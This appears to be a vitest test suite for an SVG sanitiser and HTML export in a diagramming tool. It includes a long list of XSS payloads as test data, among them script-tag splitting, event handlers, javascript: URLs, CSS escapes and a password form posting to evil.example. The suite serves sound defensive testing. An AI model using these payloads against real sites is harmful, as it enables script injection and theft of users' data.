import { describe, it, expect, beforeAll } from "vitest";
import { writeFileSync } from "node:fs";
import { XMLParser, XMLValidator } from "fast-xml-parser";
import * as parse5 from "parse5";
import { toHtml, sanitizeSvg } from "../src/export/html.js";
import { renderSvg } from "../src/svg.js";
import { layoutDiagram } from "../src/layout.js";
import type { IconCatalog, IconEntry } from "../src/icons/catalog.js";
import type { Diagram } from "../src/schema.js";

const ICON =
  '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 18 18">' +
  '<defs><linearGradient id="a"><stop offset="0" stop-color="#123456"/></linearGradient></defs>' +
  '<path fill="url(#a)" d="M1 1L17 1L9 17z"/><use xlink:href="#a"/></svg>';

interface P5Node {
  nodeName?: string;
  tagName?: string;
  namespaceURI?: string;
  attrs?: Array<{ name: string; value: string }>;
  childNodes?: P5Node[];
}

const OK_ELEMENTS = /^(?:svg|g|defs|symbol|use|path|rect|circle|ellipse|line|polyline|polygon|text|tspan|title|desc|linearGradient|radialGradient|stop|clipPath|mask|pattern|filter|marker|style|fe[A-Za-z]+)$/;

/** Strict inertness check over sanitised markup. */
function assertInert(out: string): void {
  const TAG = /<(\/?)([A-Za-z][^\s>\/]*)((?:\s+[^\s=>\/"]+="[^"<>]*")*)\s*\/?>/g;
  for (const m of out.matchAll(TAG)) {
    expect(m[2], `element in ${out}`).toMatch(OK_ELEMENTS);
    for (const a of m[3].matchAll(/\s+([^\s=]+)="/g)) expect(a[1], `attribute in ${out}`).not.toMatch(/^on/i);
  }
  // everything that is not a well-formed allowed tag must be free of raw angle brackets
  expect(out.replace(TAG, ""), `stray markup in ${out}`).not.toMatch(/[<>]/);
  expect(out).not.toMatch(/javascript\s*:/i);
  expect(out).not.toMatch(/@import|image-set|srcset/i);
  // no attribute value or url() points anywhere but the same document (xmlns declarations excepted)
  const markup = [...out.matchAll(TAG)].map((m) => m[0]).join("") + (out.match(/<style>[\s\S]*?<\/style>/g) ?? []).join("");
  const noNs = markup.replace(/xmlns(?::xlink)?="[^"]*"/g, "");
  expect(noNs).not.toMatch(/https?:\/\//i);
  expect(noNs).not.toMatch(/data:/i);
  for (const m of noNs.matchAll(/url\(\s*["']?\s*(.)/gi)) expect(m[1]).toBe("#");
  for (const m of noNs.matchAll(/href="([^"]*)"/g)) expect(m[1].startsWith("#")).toBe(true);
}

/** The sanitised diagram fragment inside the page. */
function diagramFragment(html: string): string {
  const open = '<div class="diagram">';
  return html.slice(html.indexOf(open) + open.length, html.indexOf("</div>\n<aside"));
}

const PAYLOADS: string[] = [
  "<scr<script>ipt>alert(1)</scr<script>ipt>",
  "<scr<iframe>ipt>alert(1)</scr<iframe>ipt>",
  "<scr<set/>ipt>alert(1)</scr<set/>ipt>",
  '<svg x=a"b onload=alert(1)>',
  '<img x=a"b src=x onerror=alert(1)>',
  '<!a <g x="><img src=x onerror=alert(1)>">',
  '</1 <g x="><img src=x onerror=alert(1)>">',
  '<?a <g x="?><img src=x onerror=alert(1)>">',
  '<p><style><g x="</style><img src=x onerror=alert(1)>">',
  "<svg><img src=x onerror=alert(1) ",
  '<img src="https://evil.example/t.png">',
  '<img srcset="https://evil.example/t.png 1x">',
  "<p><video poster=https://evil.example/p.png src=https://evil.example/v.mp4>",
  '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
  '<p><form action="https://evil.example/"><input type="password">',
  "<style>.c{background:\\75 rl(https://evil.example/x.png)}</style>",
  '<style>@\\69mport "https://evil.example/a.css";</style>',
  '<style>.c{background:image-set("https://evil.example/x.png" 1x)}</style>',
  "<g style=\"background-image:image-set('https://evil.example/x.png' 1x)\"/>",
  "<SCRIPT>alert(1)</SCRIPT>",
  '<svg ONLOAD="alert(1)"><g OnClick=alert(2)>',
  '<svg on\nload="alert(1)">',
  '<svg on/*x*/load="alert(1)">',
  '<svg on\u0000load="alert(1)" \u0000onclick=x()><scr\u0000ipt>alert(1)</script>',
  '<a href=" &#106;avascript:alert(1)">x</a>',
  '<use href="data:image/svg+xml;base64,AAAA"/>',
  "<animate attributeName=href values=javascript:alert(1)>",
  "<!-- --><script>alert(1)</script>",
  "<![CDATA[<script>alert(1)</script>]]>",
  '<g style="fill:&#117;rl(https://evil.example/a)"/>',
  '<rect fill="\\75rl(https://evil.example/a)"/>',
];

const REPROS: string[] = [
  '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 18 18"><title>x<rect width="18" height="18"/></svg>',
  '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 18 18"><desc><title>swallowed</svg>',
  "</svg><title>",
  "<svg><desc><title>x",
  "<svg><g><g></svg>",
  "</g></g><svg>",
  "<svg><title><g><rect/></g>text</title><rect/></svg>",
  "<svg><desc><style>.a{fill:red}</style>t</desc></svg>",
];
PAYLOADS.push(...REPROS);

const wellFormed = (out: string) => XMLValidator.validate(`<r>${out}</r>`) === true;

function catalog(): IconCatalog {
  const entry = (id: string): IconEntry => ({ id, provider: "azure", label: id, file: id });
  return {
    resolve: (k) => (k === "azure.a" ? entry(k) : undefined),
    has: (id) => id === "azure.a",
    svg: () => ICON,
    list: () => [entry("azure.a")],
  };
}

function diagram(over: Partial<Diagram> = {}): Diagram {
  return {
    schemaVersion: 1,
    title: "Orders & <Platform>",
    summary: "Handles orders.",
    requirements: ["Low latency"],
    useCases: ["Place an order"],
    nodes: [
      { id: "n1", label: "Alpha", icon: "azure.a", note: "Front door note" },
      { id: "n2", label: "Beta", icon: "azure.a" },
      { id: "n3", label: "Gamma", icon: "azure.a", note: "Third note" },
    ],
    groups: [{ id: "g1", label: "Net", provider: "azure", kind: "vnet", children: ["n1", "n2", "n3"] }],
    edges: [{ id: "e1", from: "n1", to: "n2", label: "calls", style: "solid" } as Diagram["edges"][number]],
    assumptions: ["Assume ASSUMPTION-ONE"],
    risks: ["Risk RISK-ONE"],
    openQuestions: ["Question QUESTION-ONE?"],
    securityNotes: ["Sec SEC-ONE"],
    costNotes: ["Cost COST-ONE"],
    ...over,
  };
}

async function build(d: Diagram) {
  const l = await layoutDiagram(d);
  const { svg } = renderSvg(d, l, catalog(), { showNumbers: true });
  return { l, svg, html: toHtml(d, svg, l.numbering) };
}

describe("toHtml", () => {
  it("is a self-contained document with no external resource references", async () => {
    const { html } = await build(diagram());
    expect(html.startsWith("<!doctype html>")).toBe(true);
    expect(html).toContain('<html lang="en">');
    expect(html).toContain('<meta charset="utf-8">');
    expect(html).toContain('name="viewport"');
    expect(html).toContain("<title>Orders &amp; &lt;Platform&gt;</title>");
    expect(html).not.toMatch(/\b(?:src|href|action|poster)\s*=\s*["']?\s*(?:https?:)?\/\//i);
    expect(html).not.toMatch(/url\(\s*["']?\s*(?:https?:)?\/\//i);
    expect(html).not.toMatch(/@import/i);
    expect(html).not.toMatch(/<link\b/i);
  });

  it("lists all panel sections and texts, and omits empty ones", async () => {
    const { html } = await build(diagram());
    for (const t of ["Handles orders.", "Low latency", "Place an order", "SEC-ONE", "COST-ONE", "ASSUMPTION-ONE", "RISK-ONE", "QUESTION-ONE"])
      expect(html).toContain(t);
    const { html: h2 } = await build(diagram({ risks: [], costNotes: [], summary: "" }));
    expect(h2).not.toContain("RISK-ONE");
    expect(h2).not.toMatch(/>\s*Risks\s*</);
    expect(h2).not.toMatch(/>\s*Cost notes\s*</);
    expect(h2).toMatch(/>\s*Assumptions\s*</);
  });

  it("numbers notes to match the numbering map, in numbering order, including nodes without notes", async () => {
    const d = diagram();
    const { l, html } = await build(d);
    for (const n of d.nodes) {
      const num = l.numbering[n.id];
      const m = html.match(new RegExp(`<li[^>]*data-note="${n.id}"[^>]*>([\\s\\S]*?)</li>`));
      expect(m, n.id).toBeTruthy();
      expect(m![1]).toContain(`>${num}<`);
      expect(m![1]).toContain(n.label);
      if (n.note) expect(m![1]).toContain(n.note);
    }
    const order = [...html.matchAll(/<li[^>]*data-note="([^"]+)"/g)].map((m) => m[1]);
    const expected = Object.entries(l.numbering)
      .sort((a, b) => a[1] - b[1])
      .map(([id]) => id);
    expect(order).toEqual(expected);
  });

  it("keeps data-node hooks, includes keyboard/hover script and print/reduced-motion CSS", async () => {
    const { html } = await build(diagram());
    expect(html).toContain('data-node="n1"');
    expect(html).toContain("<script>");
    expect(html).toContain("prefers-reduced-motion");
    expect(html).toContain("@media print");
    expect(html).toContain("focus-visible");
    expect(html).toContain("scrollIntoView");
  });

  it("escapes all diagram text", async () => {
    const evil = "<script>alert(1)</script>";
    const evil2 = '"><img src=x onerror=y>';
    const d = diagram({
      title: evil,
      summary: evil2,
      requirements: [evil],
      useCases: [evil2],
      assumptions: [evil],
      risks: [evil2],
      openQuestions: [evil],
      securityNotes: [evil2],
      costNotes: [evil],
      nodes: [
        { id: "n1", label: evil, icon: "azure.a", note: evil2 },
        { id: "n2", label: evil2, icon: "azure.a", note: evil },
      ],
      groups: [{ id: "g1", label: "Net", provider: "azure", kind: "vnet", children: ["n1", "n2"] }],
      edges: [],
    });
    const { html } = await build(d);
    expect(html).not.toContain("<script>alert(1)");
    expect(html).not.toContain("<img");
    expect(html).not.toContain('"><img');
    expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(html.match(/<script\b/gi)!.length).toBe(1); // only ours
  });

  it("sanitises a hostile SVG but keeps benign references", () => {
    const hostile =
      '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 10 10" onload="x()">' +
      "<script>alert(1)</script><SCRIPT type='x'>alert(2)</SCRIPT>" +
      "<foreignObject><div>hi</div></foreignObject>" +
      '<defs><linearGradient id="i0-a"/><style>@import url(https://evil.example/a.css);.c{fill:url(#i0-a)}.d{background:url(https://evil.example/b.png)}</style></defs>' +
      '<a xlink:href="javascript:alert(1)"><text>x</text></a>' +
      '<image href="https://evil.example/x.png" width="1"/>' +
      '<animate attributeName="href" values="javascript:alert(4)"/>' +
      "<g data-node=\"n1\" onclick='x()' onmouseover = x()><use xlink:href=\"#i0-a\"/><rect fill=\"url(#i0-a)\" href=\"#i0-a\"/></g>" +
      "</svg>";
    const html = toHtml(diagram(), hostile, { n1: 1, n2: 2, n3: 3 });
    const svg = html.slice(html.indexOf("<svg"), html.lastIndexOf("</svg>") + 6);
    expect(svg).not.toContain("evil.example");
    expect(svg).toContain('data-node="n1"');
    expect(svg).toContain('xlink:href="#i0-a"');
    expect(svg).toContain('href="#i0-a"');
    expect(svg).toContain("fill:url(#i0-a)");
    expect(svg).toContain('fill="url(#i0-a)"');
    expect(svg).toContain('viewBox="0 0 10 10"');
    assertInert(svg);
    expect(html.match(/<script\b/gi)!.length).toBe(1);
  });

  it.each(PAYLOADS)("neutralises payload %#: %s", (payload) => {
    const out = sanitizeSvg(payload);
    assertInert(out);
    expect(wellFormed(out), out).toBe(true);
    expect(sanitizeSvg(out)).toBe(out); // idempotent
    const html = toHtml(diagram(), payload, { n1: 1 });
    const frag = diagramFragment(html);
    assertInert(frag);
    expect(html.match(/<script\b/gi)!.length).toBe(1);
  });

  it("is idempotent on a real rendered SVG and preserves it up to normalisation", async () => {
    const { svg, html } = await build(diagram());
    const once = sanitizeSvg(svg);
    expect(sanitizeSvg(once)).toBe(once);
    const p = new XMLParser({ ignoreAttributes: false });
    expect(p.parse(once)).toEqual(p.parse(svg));
    for (const k of ['data-node="n1"', 'data-group="g1"', 'href="#i0-a"', "url(#i0-a)", 'id="i0-a"']) expect(once).toContain(k);
    expect(XMLValidator.validate(once)).toBe(true);
    expect(html).toContain(once);
  });

  it("survives a hostile icon end to end (catalog -> renderSvg -> toHtml)", async () => {
    const evilIcon =
      '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 18 18" onload="alert(1)">' +
      "<scr<script>ipt>alert(1)</scr<script>ipt><script>alert(2)</script>" +
      '<image href="https://evil.example/x.png"/><g onclick="x()"><path d="M1 1L17 1L9 17z" fill="url(https://evil.example/f)"/></g>' +
      "<style>.c{background:\\75 rl(https://evil.example/x.png)}</style><img src=x onerror=alert(3)></svg>";
    const entry: IconEntry = { id: "azure.a", provider: "azure", label: "a", file: "a" };
    const cat: IconCatalog = { resolve: () => entry, has: () => true, svg: () => evilIcon, list: () => [entry] };
    const d = diagram();
    const l = await layoutDiagram(d);
    const { svg } = renderSvg(d, l, cat, { showNumbers: true });
    const html = toHtml(d, svg, l.numbering);
    const frag = diagramFragment(html);
    expect(frag).toContain('data-node="n1"');
    assertInert(frag);
    expect(html.match(/<script\b/gi)!.length).toBe(1);
    expect(html).not.toContain("onerror");
  });

  it("stays inert and idempotent on randomly spliced fragments (4000 cases)", () => {
    const frags = ["<", ">", "<g ", "</g>", '"', "'", "=", " x=", " onclick=", "<script>", "</script>", "<style>", "</style>", "<!--", "-->",
      "<![CDATA[", "]]>", "<?", "?>", "<!", "/", "&#106;", "&", "url(", "https://evil.example/", "#a", " href=", "<img src=x onerror=y>", "\\75 ", "{", "}", ";", "\u0000", "<svg", "<use", "<a"];
    let seed = 12345;
    const rnd = () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
    for (let n = 0; n < 4000; n++) {
      let s = "";
      for (let k = 0, len = 3 + Math.floor(rnd() * 14); k < len; k++) s += frags[Math.floor(rnd() * frags.length)];
      const out = sanitizeSvg(s);
      assertInert(out);
      expect(sanitizeSvg(out), s).toBe(out);
    }
  });

  it("closes unbalanced tags and keeps title/desc text-only", () => {
    expect(sanitizeSvg("</svg><title>")).toBe("<title></title>");
    expect(sanitizeSvg("<svg><desc><title>x")).toBe("<svg><desc>x</desc></svg>");
    expect(sanitizeSvg("<svg><g><g></svg>")).toBe("<svg><g><g></g></g></svg>");
    expect(sanitizeSvg("</g></g><svg>")).toBe("<svg></svg>");
    expect(sanitizeSvg('<svg><title>x<rect width="1"/></svg>')).toBe("<svg><title>x</title></svg>");
  });

  it("handles 5000-level nesting without recursion", () => {
    const deep = "<g>".repeat(5000) + "x" + "</g>".repeat(2500);
    const out = sanitizeSvg(deep);
    expect(out.match(/<g>/g)!.length).toBe(5000);
    expect(out.match(/<\/g>/g)!.length).toBe(5000);
    expect(sanitizeSvg(out)).toBe(out);
  });

  it.each(PAYLOADS)("keeps the page structure intact in a real HTML parser: %#", (payload) => {
    const out = sanitizeSvg(payload);
    const page = `<!doctype html><html><body><div class="diagram"><svg>${out}</svg></div><aside id="panel"><p>notes</p></aside><script>1</script></body></html>`;
    const doc = parse5.parse(page) as unknown as P5Node;
    const all: P5Node[] = [];
    const stack: P5Node[] = [doc];
    while (stack.length) {
      const n = stack.pop()!;
      all.push(n);
      stack.push(...(n.childNodes ?? []));
    }
    const diagram = all.find((n) => n.tagName === "div" && n.attrs?.some((a) => a.name === "class" && a.value === "diagram"))!;
    expect(diagram).toBeTruthy();
    const aside = all.find((n) => n.tagName === "aside")!;
    expect(aside, "aside survived").toBeTruthy();
    expect(all.some((n) => n.tagName === "script" && n.namespaceURI === parse5.html.NS.HTML)).toBe(true);
    // aside and script are siblings of the diagram, not inside it
    const inside: P5Node[] = [];
    const st: P5Node[] = [...(diagram.childNodes ?? [])];
    while (st.length) {
      const n = st.pop()!;
      inside.push(n);
      st.push(...(n.childNodes ?? []));
    }
    expect(inside.some((n) => n.tagName === "aside" || n.tagName === "script")).toBe(false);
    for (const n of inside) if (n.tagName) expect(n.namespaceURI, `${n.tagName} in ${out}`).toBe(parse5.html.NS.SVG);
  });

  it("scopes icon CSS to class/id selectors only", () => {
    const css = "aside,.panel{display:none}body::before{content:'x'}*{opacity:0}svg text{fill:red}a[href]{x:1}@media print{.a{fill:red}}.keep{fill:red}#k .c,.d>.e{stroke:blue}.x:hover{fill:#fff}.p,body{fill:red}";
    const out = sanitizeSvg(`<svg><style>${css}</style></svg>`);
    const body = out.slice(out.indexOf("<style>") + 7, out.indexOf("</style>"));
    expect(body.split("\n")).toEqual([".keep{fill:red}", "#k .c,.d&gt;.e{stroke:blue}", ".x:hover{fill:#fff}"]);
  });

  it("a hostile icon cannot hijack node or note hooks (end to end)", async () => {
    const evilIcon =
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 18 18" data-node=n1>' +
      "<g data-node=n1 DATA-NOTE = n1 class=lbl><text class=lbl>HIJACK</text></g>" +
      "<g/data-node='n1'><rect class=a id=b /></g><style>.a{fill:red}</style></svg>";
    const entry: IconEntry = { id: "azure.a", provider: "azure", label: "a", file: "a" };
    const cat: IconCatalog = { resolve: () => entry, has: () => true, svg: () => evilIcon, list: () => [entry] };
    const d = diagram();
    const l = await layoutDiagram(d);
    const { svg } = renderSvg(d, l, cat, { showNumbers: true });
    const html = toHtml(d, svg, l.numbering);
    const frag = diagramFragment(html);
    expect(frag.match(/data-node="n1"/g)!.length).toBe(1);
    expect(frag).not.toMatch(/data-note/i);
    expect(frag).toContain('class="i0-a"');
    expect(frag).toContain(".i0-a{fill:red}");
    // the single n1 group is the renderer's own wrapper (icon svg first, then the label), not the icon's
    expect(frag).toContain('<g data-node="n1"><svg x="');
    expect(frag).toContain("Alpha");
    // page script looks nodes up only among top-level groups and notes only in the panel
    expect(html).toContain("aside.panel li[data-note]");
    expect(html).toContain("closest('[data-node]')");
  });

  describe("real path: hostile icons -> renderSvg -> toHtml -> parse5", () => {
    const NS = { svg: "http://www.w3.org/2000/svg" };
    const ROOT = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 18 18">';
    const HOSTILE_ICONS: string[] = [
      ROOT + "</svg></svg><title/></svg>",
      ROOT + "</g></g></g><title/></svg>",
      "</svg></svg><desc/>",
      ROOT + '<title>x<rect width="18" height="18"/></svg>',
      "<TITLE />x",
      ROOT + '<defs><style>.c{fill:red}</style></defs><g class="c"><tit]]><g></svg></svg>l<title/>>t</title></svg>',
      ROOT + "<desc><title>swallowed</svg>",
      ROOT + "<foreignObject><p></svg><title></foreignObject></svg>",
      ROOT + "</svg><script>alert(1)</script><svg>",
    ];
    const BENIGN = ROOT + '<path d="M1 1L17 1L9 17z" fill="#123"/></svg>';

    function realDiagram(): Diagram {
      return diagram({
        nodes: [
          { id: "n1", label: "HostileNode", icon: "x.hostile", note: "h" },
          { id: "n2", label: "BetaNode", icon: "x.ok", note: "b" },
          { id: "n3", label: "GammaNode", icon: "x.ok", note: "g" },
        ],
        groups: [{ id: "g1", label: "Net", provider: "azure", kind: "vnet", children: ["n1", "n2", "n3"] }],
        edges: [{ id: "e1", from: "n2", to: "n3", label: "calls", style: "dashed" } as Diagram["edges"][number]],
      });
    }
    let layout: Awaited<ReturnType<typeof layoutDiagram>>;
    const D = realDiagram();
    beforeAll(async () => {
      layout = await layoutDiagram(D);
    });
    function cat(hostile: string, ok = BENIGN): IconCatalog {
      const entry = (id: string): IconEntry => ({ id, provider: "azure", label: id, file: id });
      return {
        resolve: (k) => entry(k),
        has: () => true,
        svg: (id) => (id === "x.hostile" ? hostile : ok),
        list: () => [],
      };
    }
    function pageFor(hostile: string, ok = BENIGN): string {
      const { svg } = renderSvg(D, layout, cat(hostile, ok), { showNumbers: true });
      return toHtml(D, svg, layout.numbering);
    }
    function walk(root: P5Node): P5Node[] {
      const all: P5Node[] = [];
      const st: P5Node[] = [root];
      while (st.length) {
        const n = st.pop()!;
        all.push(n);
        for (let k = (n.childNodes ?? []).length - 1; k >= 0; k--) st.push(n.childNodes![k]);
      }
      return all;
    }
    const textOf = (n: P5Node): string =>
      walk(n)
        .filter((x) => x.nodeName === "#text")
        .map((x) => (x as unknown as { value: string }).value)
        .join("");
    /** Returns a list of invariant violations (empty = good). */
    function violations(html: string, nodes = D.nodes): string[] {
      const bad: string[] = [];
      const doc = parse5.parse(html) as unknown as P5Node;
      const all = walk(doc);
      const hasClass = (n: P5Node, c: string) => n.attrs?.some((a) => a.name === "class" && a.value.split(/\s+/).includes(c));
      const aside = all.find((n) => n.tagName === "aside" && hasClass(n, "panel"));
      if (!aside) bad.push("aside.panel missing");
      const scripts = all.filter((n) => n.tagName === "script");
      if (scripts.length !== 1 || !textOf(scripts[0]).includes("data-node")) bad.push(`scripts: ${scripts.length}`);
      const diagramEl = all.find((n) => n.tagName === "div" && hasClass(n, "diagram"));
      if (!diagramEl) return [...bad, "diagram missing"];
      const inside = walk(diagramEl).slice(1);
      for (const n of inside)
        if (n.tagName && n.namespaceURI !== NS.svg) bad.push(`non-SVG element ${n.tagName}`);
      for (const n of nodes) {
        const owners = inside.filter((e) => e.attrs?.some((a) => a.name === "data-node" && a.value === n.id));
        if (owners.length !== 1) bad.push(`data-node=${n.id} x${owners.length}`);
        if (n.id !== "n1" && !inside.some((e) => e.tagName === "text" && textOf(e).includes(n.label))) bad.push(`label ${n.label} lost`);
      }
      if (!inside.some((e) => e.tagName === "text" && textOf(e).includes("Solid line"))) bad.push("legend lost");
      // inertness of the diagram fragment (markup only: tags and style bodies; text is escaped and inert)
      const frag = html.slice(html.indexOf('<div class="diagram">') + 21, html.indexOf("</div>\n<aside"));
      if (/<script|<img|<iframe|<foreignObject/i.test(frag)) bad.push("live element");
      const markup = (frag.match(/<[A-Za-z][^>]*>/g) ?? []).join("") + (frag.match(/<style>[\s\S]*?<\/style>/g) ?? []).join("");
      if (/[\s"'/]on[a-z]+\s*=/i.test(markup.replace(/="[^"]*"/g, '=""'))) bad.push("handler attribute");
      const noNs = markup.replace(/xmlns(?::xlink)?="[^"]*"/g, "");
      for (const m of noNs.matchAll(/\s([^\s="]+)="([^"]*)"/g))
        if (/^(?:xlink:)?href$|^src$/i.test(m[1]) && !m[2].startsWith("#")) bad.push("external href");
      if (/url\(\s*["']?(?!#)/i.test(noNs)) bad.push("external url()");
      if (/https?:\/\//i.test(noNs)) bad.push("external URL in markup");
      return bad;
    }

    it.each(HOSTILE_ICONS)("keeps page and diagram intact: %#", (icon) => {
      const html = pageFor(icon);
      expect(violations(html), html.slice(html.indexOf('<div class="diagram">'), html.indexOf("</div>\n<aside"))).toEqual([]);
    });

    it("embeds every earlier payload, raw and wrapped in a root svg, safely", () => {
      const bad: string[] = [];
      for (const p of PAYLOADS) for (const icon of [p, ROOT + p + "</svg>"]) bad.push(...violations(pageFor(icon)).map((v) => `${v} <= ${icon}`));
      expect(bad).toEqual([]);
    });

    it("2000 random unbalanced mutations: no counterexamples", () => {
      const frags = ["<", ">", "</svg>", "</g>", "<g>", "<title>", "</title>", "<title/>", "<desc>", "<TITLE />", "<svg>", "<style>", "</style>",
        '"', "'", "=", "/", "<!--", "-->", "<![CDATA[", "]]>", "<?", "<tit]]>", "<script>alert(1)</script>", "<img src=x onerror=y>",
        " onload=x ", ' href="https://evil.example/x"', "url(https://evil.example/a)", "<foreignObject>", "<a href=javascript:1>"];
      const seeds = [...HOSTILE_ICONS, ...PAYLOADS];
      let seed = 987654321;
      const rnd = () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
      const fails: string[] = [];
      for (let n = 0; n < 2000; n++) {
        let s = seeds[Math.floor(rnd() * seeds.length)];
        for (let k = 0, m = 1 + Math.floor(rnd() * 4); k < m; k++) {
          const at = Math.floor(rnd() * (s.length + 1));
          const op = rnd();
          if (op < 0.4) s = s.slice(0, at) + frags[Math.floor(rnd() * frags.length)] + s.slice(at);
          else if (op < 0.7) s = s.slice(0, at) + s.slice(at + 1 + Math.floor(rnd() * 8));
          else if (op < 0.85) s = s.slice(0, at);
          else s = ROOT + s;
        }
        const v = violations(pageFor(s));
        if (v.length) fails.push(`${JSON.stringify(s)} => ${v.join("; ")}`);
      }
      console.log(`mutation counterexamples: ${fails.length}`);
      expect(fails.slice(0, 3)).toEqual([]);
    });

    it("namespaces icon CSS so it can only target the icon's own names", () => {
      const css =
        ".panel{display:none}.layout{visibility:hidden}.top:after{content:'x'}.ca-active{filter:none}#panel{x:y}" +
        ".a:before{content:'x'}.a::after{content:'y'}.b:first-line{fill:red}.c:marker{fill:red}.d:selection{fill:red}.e:backdrop{fill:red}.f:first-letter{fill:red}" +
        ".ok:hover{fill:red}.g1,#g2 .g3{fill:url(#grad)}";
      const html = pageFor(ROOT + `<style>${css}</style><rect class="panel top layout ca-active" id="panel"/></svg>`);
      const frag = html.slice(html.indexOf('<div class="diagram">'), html.indexOf("</div>\n<aside"));
      const bodies = (frag.match(/<style>[\s\S]*?<\/style>/g) ?? []).join("\n");
      for (const name of ["panel", "layout", "top", "ca-active"]) expect(bodies).not.toMatch(new RegExp(`(^|[^\\w-])[.#]${name}(?![\\w-])`));
      expect(bodies).toContain(".i0-panel{display:none}");
      expect(bodies).toContain("#i0-panel{x:y}");
      expect(bodies).toContain(".i0-ok:hover{fill:red}");
      expect(bodies).toContain(".i0-g1,#i0-g2 .i0-g3{fill:url(#i0-grad)}");
      expect(bodies).not.toMatch(/:(before|after|first-line|first-letter|marker|selection|backdrop)/);
      expect(frag).toContain('class="i0-panel i0-top i0-layout i0-ca-active"');
      expect(frag).toContain('id="i0-panel"');
    });

    it("namespaces ids, classes and references per icon, from tokenised attributes", () => {
      const icon0 =
        ROOT + '<linearGradient/id=i1-k ><stop offset="0"/></linearGradient><g x="1"class=lbl ><rect/id=panel /></g>' +
        '<text>class=foo</text><g data-nodes="x" DATA-NODE=n1 data-note=n1 /></svg>';
      const icon1 = ROOT + '<linearGradient id="k"><stop offset="0"/></linearGradient><rect fill="url(#k)"/><use xlink:href="#k"/></svg>';
      const entry = (id: string): IconEntry => ({ id, provider: "azure", label: id, file: id });
      const c: IconCatalog = { resolve: (k) => entry(k), has: () => true, svg: (id) => (id === "x.hostile" ? icon0 : icon1), list: () => [] };
      const { svg } = renderSvg(D, layout, c, { showNumbers: true });
      const html = toHtml(D, svg, layout.numbering);
      const frag = html.slice(html.indexOf('<div class="diagram">'), html.indexOf("</div>\n<aside"));
      expect(frag).toContain('id="i0-i1-k"');
      expect(frag).toContain('class="i0-lbl"');
      expect(frag).toContain('id="i0-panel"');
      expect(frag).toContain('data-nodes="x"');
      expect(frag).toContain(">class=foo</text>");
      expect(frag).not.toMatch(/data-note/);
      expect(frag.match(/data-node="n1"/g)!.length).toBe(1);
      const doc = parse5.parse(html) as unknown as P5Node;
      const all = walk(doc);
      const ids = all.flatMap((n) => (n.attrs ?? []).filter((a) => a.name === "id").map((a) => a.value));
      expect(new Set(ids).size).toBe(ids.length);
      // every reference resolves to an id inside the same icon wrapper (nested svg directly under a node group)
      const diag = all.find((n) => n.tagName === "div" && n.attrs?.some((a) => a.name === "class" && a.value === "diagram"))!;
      let checked = 0;
      for (const w of walk(diag).filter((n) => n.tagName === "svg" && (n as unknown as { parentNode: P5Node }).parentNode.attrs?.some((a) => a.name === "data-node"))) {
        const inner = walk(w);
        const own = new Set(inner.flatMap((n) => (n.attrs ?? []).filter((a) => a.name === "id").map((a) => a.value)));
        for (const n of inner)
          for (const a of n.attrs ?? []) {
            const m = /^url\(#([^)]*)\)$/.exec(a.value) ?? (/^(?:xlink:)?href$/.test(a.name) ? /^#(.*)$/.exec(a.value) : null);
            if (m) {
              checked++;
              expect(own.has(m[1]), `${a.name}=${a.value}`).toBe(true);
            }
          }
      }
      expect(checked).toBeGreaterThanOrEqual(4);
    });

  });

  it.runIf(process.env.WRITE_SAMPLES === "1")("writes a sample", async () => {
    const { html } = await build(diagram());
    writeFileSync("../../../../.superpowers/sdd/2026-12-09-solution-architecture-plugin/task-7-sample.html", html);
  });
});
